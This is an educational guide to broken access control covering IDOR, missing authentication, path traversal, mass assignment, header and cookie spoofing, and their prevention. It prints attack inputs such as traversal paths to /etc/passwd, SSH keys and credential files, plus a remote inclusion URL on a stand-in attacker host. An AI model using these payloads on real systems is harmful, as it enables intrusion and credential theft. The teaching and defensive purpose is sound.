# Broken Access Control

## Overview

Broken access control is a critical vulnerability where **the system fails to properly verify that a user has permission to perform an action or access a resource**. The application doesn't adequately enforce **who** can access **what**, allowing unauthorized users to:

- Access other users' data
- Perform privileged actions without authorization
- Read/modify files they shouldn't have access to
- Escalate privileges
- Set fields they shouldn't be able to modify

### Core Principle

**Complete Mediation**: Every access request must be checked against the access control database, **every single time**—even for internal operations. Never cache permissions blindly or assume a user's authorization persists.

---

## Common Broken Access Control Vulnerabilities

## 1. Insecure Direct Object References (IDOR)

### What It Is

Users can access objects (records, files, resources) by directly referencing them through user-supplied input, **without the system checking if they have permission** to access that specific object.

### Vulnerable Code Example

```python
GET /student/grades?id=10050
```

The application returns grades for student ID 10050 without verifying:
- Does the requesting user own these grades?
- Are they a teacher with permission to view them?
- Or do they simply check if the ID exists in the database?

### Attack Scenario

**Legitimate Access:**
```
GET /student/grades?id=10050  # Your own grades - allowed
```

**Malicious Access:**
```
GET /student/grades?id=10051  # Someone else's grades - no check!
```

**Result:** Attacker sees another student's grades, GPA, transcript, or other sensitive information.

### Real-World Examples
- Changing ID in URL to access other users' accounts
- Modifying API requests: `/api/users/123/profile` → `/api/users/124/profile`
- Direct access to file IDs: `/documents/download?doc_id=5` → `/documents/download?doc_id=1`
- Order/invoice enumeration: `/orders/12345` → `/orders/12346`

### Why It's Dangerous
- No authentication required beyond login
- Predictable IDs (sequential numbers) make enumeration trivial
- Attackers can discover and access vast amounts of data
- Complete exposure of sensitive personal/financial information

### Prevention: Always Check Ownership

✅ **On Every Request, Verify Authorization:**
```python
# Every endpoint that accesses user data must check
if current_user.id != resource.owner_id:
    return 403  # Forbidden - not your resource

# Or for role-based access
if not current_user.has_role('admin'):
    if current_user.id != resource.owner_id:
        return 403
```

**Key Principles:**
- Never trust user-supplied IDs
- Always verify the requesting user owns/can access the resource
- Check **every time**—no caching permissions
- Apply to all endpoints: web pages, APIs, downloads

✅ **Use UUIDs Instead of Sequential IDs**
```python
# BAD: Predictable sequential IDs
user_id = 10050  # Easy to enumerate: 10051, 10052, etc.

# GOOD: Random UUIDs
user_id = "550e8400-e29b-41d4-a716-446655440000"  # Hard to guess
```

**Note:** UUIDs make enumeration harder but **do not replace authorization checks**—they are a security-through-obscurity layer, not the primary defense.

**Proper Multi-Layer Defense:**
1. Use UUIDs (makes enumeration hard)
2. **Always check authorization** (makes access impossible without permission)
3. Rate limit ID enumeration attempts
4. Log and monitor access patterns

---

## 2. Missing Authentication

### What It Is

Endpoints, resources, or downloads are accessible without any authentication check, allowing anyone (including unauthenticated users) to access sensitive data or perform actions.

### Vulnerable Scenarios

**Scenario 1: Unprotected API Endpoints**
```
GET /api/admin/users  # No login required - lists all users
GET /api/admin/settings  # Exposes system configuration
GET /api/reports/financial  # Public financial reports
```

**Scenario 2: Unprotected Uploads/Downloads**
```
GET /uploads/invoices/2024-01-15.pdf  # Anyone can download
GET /backups/database.sql  # Unprotected backup accessible
POST /api/import  # Anyone can import data without authentication
```

**Scenario 3: Direct File Access**
```
GET /files/receipts/order_12345.pdf  # No login, anyone can access
GET /documents/contracts/secret_deal.docx  # Public access to confidential files
```

### Attack Impact
- Complete database exposure
- Financial records theft
- Configuration/security information leakage
- Unauthorized data modification or deletion
- Lateral movement into systems

### Prevention: Require Authentication

✅ **Protect All Sensitive Endpoints**
```python
@require_auth  # Decorator to enforce authentication
def get_user_data(user_id):
    return user_data

@require_auth  # Even internal/admin endpoints
def admin_settings():
    return settings

@require_auth  # Downloads need authentication too
def download_invoice(invoice_id):
    return file_content
```

**Best Practices:**
- Require authentication for **all** sensitive endpoints
- No exceptions for "internal" or "admin" APIs—they're still accessible
- Protect file downloads and uploads
- Check authentication before processing requests
- Use session tokens or API keys that expire
- Log all access attempts

---

## 3. Path Traversal (Directory Traversal)

### What It Is

An attacker uses special path sequences (like `../`) to escape the intended directory and access files outside the allowed scope.

### Vulnerable Code Example
```python
# User supplies filename, server uses it directly
GET /files?file=report.pdf  # Intended: /allowed_files/report.pdf

GET /files?file=../../../../etc/passwd  # Attacks: /etc/passwd
# Server resolves: /allowed_files/../../../../etc/passwd = /etc/passwd
```

### Attack Scenarios

**Scenario 1: Escaping File Directory**
```
GET /files?file=../../../etc/passwd  # Read system password file
GET /files?file=../../config.json  # Access configuration file
GET /files?file=../../../app/database.sqlite  # Read database
```

**Scenario 2: Local File Inclusion (LFI)**
```python
include($_GET['page']);  # PHP includes whatever file user specifies

# Legitimate:
?page=about.php  # Includes ./about.php

# Malicious:
?page=../../../../etc/passwd  # Includes /etc/passwd
?page=../uploads/shell.php  # Includes uploaded shell script
?page=http://attacker.com/malware.php  # Remote code inclusion
```

**Scenario 3: Web Server Root Escape**
```
GET /download?file=../../../../windows/system32/config/sam  # Windows SAM file
GET /download?file=../../ssh/id_rsa  # SSH private keys
GET /download?file=../../../app/secret.env  # Environment with credentials
```

### Why It's Dangerous
- **Information Disclosure**: Read sensitive files (config, database, source code)
- **Remote Code Execution**: Include uploaded/remote PHP files and execute them
- **System Access**: Read password files, SSH keys, database files
- **Credential Theft**: Environment files with API keys, database passwords

### Prevention: Sanitize and Validate Paths

✅ **Strategy 1: Validate Allowed Directory**
```python
import os

allowed_dir = "/var/www/files"
requested_file = "/files?file=../../../../etc/passwd"

# Normalize the path and check if it's within allowed directory
full_path = os.path.normpath(os.path.join(allowed_dir, requested_file))
if not full_path.startswith(allowed_dir):
    return 403  # Forbidden - trying to escape directory

serve_file(full_path)
```

✅ **Strategy 2: Block Dangerous Sequences**
```python
if "../" in requested_file or "..\\" in requested_file:
    return 400  # Bad request

if "etc" in requested_file or "passwd" in requested_file:
    return 400  # Blacklist dangerous names
```

**Note:** Blacklisting is weak—attackers can use `..%252f` (double encoding) or `..\\` (backslash).

✅ **Strategy 3: Use Whitelists**
```python
allowed_files = {
    "report1.pdf",
    "report2.pdf",
    "summary.docx"
}

if requested_file not in allowed_files:
    return 403  # Only these files are allowed

serve_file(os.path.join(allowed_dir, requested_file))
```

**Best Practices:**
- Use whitelist approach (allowed files, not blocked files)
- Normalize paths and verify they stay within the directory
- Never include user input in `include()`, `require()`, `open()` statements
- Use a file server or object storage (S3, Azure Blob) instead of filesystem
- Never allow users to specify full file paths

---

## 4. Client-Side Authorization & Privilege Escalation

### What It Is

Clients can modify fields, headers, or parameters that should only be set by the server or by privileged users. This allows:
- Setting privilege/role fields to become an admin
- Trusting forwarding headers from the client
- Mass assignment of sensitive fields
- Cookie/token manipulation

### Vulnerable Scenarios

**Scenario 1: Privilege/Role Field Manipulation**
```python
# Registration form - user sends:
POST /register
{
    "username": "attacker",
    "password": "secret",
    "email": "attacker@evil.com"
}

# Server blindly trusts user input:
user = {
    "username": request['username'],
    "password": hash(request['password']),
    "email": request['email'],
    "is_admin": request.get('is_admin', False)  # ❌ TRUSTS CLIENT
}
```

**Attacker Sends:**
```json
{
    "username": "attacker",
    "password": "secret",
    "email": "attacker@evil.com",
    "is_admin": true  // ← I'm an admin now!
}
```

**Result:** Attacker registers as an admin with all privileges.

**Scenario 2: Forwarding Headers**
```python
# Server checks X-Forwarded-For header to identify IP
if request.headers.get('X-Forwarded-For') in ip_whitelist:
    allow_action()

# Attacker sends:
GET /admin
X-Forwarded-For: 192.168.1.1  # Spoofed to look like internal IP
# Server: "Oh, you're from 192.168.1.1, you're trusted!"
```

**Scenario 3: Mass Assignment (ORM Vulnerability)**
```python
# ORM auto-assigns all submitted fields
user = User.update(request.form)  # ❌ Updates ANY field

# Legitimate request (update email):
POST /profile
email=new@example.com

# Malicious request (also updates admin flag):
POST /profile
email=new@example.com&is_admin=true&is_premium=true
```

**Scenario 4: JWT Token Manipulation**
```python
# JWT structure: header.payload.signature
# Payload is base64 (NOT encrypted)—anyone can read it

# Your JWT:
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.xxx

# Decoded payload:
{
    "sub": "1234567890",
    "name": "John Doe",
    "iat": 1516239022,
    "is_admin": false  // ← Attacker changes to true
}

# Attacker modifies and re-signs with guessable secret
```

**Scenario 5: Cookie Manipulation**
```python
# Client-side cookie set by JavaScript (no HttpOnly flag):
document.cookie = "user_id=123; role=user"

# Attacker opens DevTools console:
document.cookie = "user_id=123; role=admin"

# Server trusts the cookie blindly
if request.cookies.get('role') == 'admin':
    allow_admin_actions()
```

### Why It's Dangerous
- **Privilege Escalation**: Become admin without credentials
- **Data Manipulation**: Modify role, email, payment status, subscription level
- **Account Takeover**: Change email/phone to lock out legitimate user
- **Business Logic Bypass**: Skip payment, upgrade to premium, etc.

### Prevention: Never Trust the Client

✅ **Rule 1: Server Controls Authorization**
```python
# BAD: Trust client
user = {
    "is_admin": request['is_admin'],  # ❌ Client decides!
    "role": request['role'],
}

# GOOD: Server decides
user = {
    "is_admin": False,  # ✅ Default to low privilege
    "role": "user",
    "email": sanitize(request['email'])
}
# Only admins can promote others (and only via explicit admin API)
```

✅ **Rule 2: Validate & Whitelist Fields**
```python
# Only these fields can be updated by the user
allowed_fields = {'email', 'phone', 'bio', 'avatar_url'}

for key in request.form.keys():
    if key not in allowed_fields:
        return 400  # Reject unexpected fields
    user[key] = request.form[key]

# Fields like is_admin, role, is_premium cannot be set by users
```

✅ **Rule 3: Protect Sensitive Headers**
```python
# Never trust forwarding headers for security decisions
# These can be spoofed by any client

# BAD:
if request.headers.get('X-Forwarded-For') == '192.168.1.1':
    trust_user()

# GOOD:
# Only trust forwarding headers if you control the proxy
# Or validate against known proxy sources
# Better: Use network isolation or VPN
```

✅ **Rule 4: Secure Cookies & Tokens**
```python
# Server-side session (secure)
session['user_id'] = user.id
session['role'] = 'admin'  # Stored server-side, cannot be modified
# Client only gets session ID

# JWT (needs signature verification)
# - Use strong, unguessable secret
# - Verify signature on EVERY request
# - Set short expiration times
# - Use HttpOnly, Secure flags on cookies
```

✅ **Rule 5: Explicit Authorization Checks**
```python
# Check ownership/role before every sensitive action
def update_email(user_id, new_email):
    if current_user.id != user_id:
        return 403  # Can only update your own email
    
    if not current_user.is_verified:
        return 403  # Must be verified to change email
    
    user = User.get(user_id)
    user.email = new_email
    return success()
```

---

## 5. Missing Authorization Across Account Contexts

### What It Is

The application allows users to:
- Access other users' data by modifying IDs/parameters
- Perform actions on behalf of other users
- Access resources from other organizations/teams
- Cross-tenant access (multi-tenant SaaS breach)

### Vulnerable Examples

```python
# BAD: No check on whose data
def get_user_profile(user_id):
    return User.get(user_id)  # Returns ANY user's profile

# GOOD: Check it's the current user or authorized viewer
def get_user_profile(user_id):
    if current_user.id != user_id and not current_user.is_admin():
        return 403
    return User.get(user_id)

# BAD: No organization check
def get_organization_data(org_id):
    return Organization.get(org_id)  # Returns ANY org's data

# GOOD: Check membership
def get_organization_data(org_id):
    org = Organization.get(org_id)
    if org not in current_user.organizations:
        return 403
    return org
```

### Real-World Breaches
- **Facebook**: Users could access other users' contact lists
- **Uber**: Attackers accessed driver/rider data via API enumeration
- **Multiple SaaS breaches**: One customer accessing another customer's data

---

## 6. Access Control Defense Principles

### Complete Mediation

✅ **Check EVERY access request against authorization database**
- No caching permissions blindly
- No "internal" exceptions
- No skipping checks in some code paths
- **Every API call, every endpoint, every file access**

### Open Design

✅ **Don't rely on security through obscurity**
- Security should work even if implementation is known
- Don't hide admin endpoints
- Don't assume attackers won't guess IDs
- Publish security best practices, not hide them

### Authentication vs. Authorization

| Aspect | Authentication | Authorization |
|--------|---|---|
| **Question** | "Who are you?" | "What can you do?" |
| **Mechanism** | Username/password, MFA, certificates | Roles, permissions, ownership checks |
| **Check** | Once at login | Every access request |
| **Failure** | Attacker can't login | Attacker gets in but can't access resources |

---

## 7. Access Control Testing Checklist

### For Each Endpoint/Resource:

✅ Can you access another user's data by changing ID?
✅ Can you skip authentication and access the endpoint?
✅ Can you path traverse to escape the intended directory?
✅ Can you manipulate role/privilege fields to become admin?
✅ Can you spoof headers (X-Forwarded-For, User-Agent, etc.)?
✅ Can you enumerate IDs to find other users' resources?
✅ Can you access other organizations' data?
✅ Can you perform admin actions without being admin?
✅ Can you download files you don't own?
✅ Are there hidden/undocumented admin endpoints?

---

## 8. Real-World Impact Examples

### IDOR Breaches
- **2017 FB/Uber**: Researchers found IDOR to access other users' accounts
- **Multiple dating apps**: Users could access other users' private messages
- **Insurance companies**: IDOR exposed health/policy information

### Path Traversal
- **WordPress plugins**: Attackers read config files via path traversal
- **Web servers**: Classic `../../../etc/passwd` on misconfigured servers
- **PHP applications**: LFI to include malicious files and execute code

### Privilege Escalation
- **Equifax**: Multiple authorization bypasses led to massive breach
- **Twitter**: Users could access other accounts via authorization bypass
- **Multiple SaaS**: Misconfigured role checks allowed privilege escalation

---

## 9. Key Takeaways

✅ **Never trust user-supplied IDs**—always check authorization  
✅ **Complete Mediation**—check permissions on EVERY access  
✅ **Require authentication** for all sensitive endpoints/resources  
✅ **Sanitize file paths**—prevent directory traversal attacks  
✅ **Never trust the client**—don't let it set privilege/role fields  
✅ **Validate all inputs**—whitelists are safer than blacklists  
✅ **Use UUIDs** to make enumeration harder (but not replace authorization)  
✅ **Secure cookies/tokens** with HttpOnly, Secure, SameSite flags  
✅ **Log access**—monitor for unusual access patterns  
✅ **Test access control**—make it a standard part of security testing  

---

## Resources

**OWASP Top 10**: Broken Access Control is #1  
**CWE-284**: Improper Access Control  
**CWE-639**: Authorization Bypass Through User-Controlled Key  
**CWE-434**: Unrestricted Upload of File with Dangerous Type  
**OWASP Testing Guide**: Authorization Testing  

---

**Sources**: ICYB_grp2_kb Wiki - Web-Security.md, Operating-System-Basics.md, Lecture-11---‐-Principles-of-Defense.md
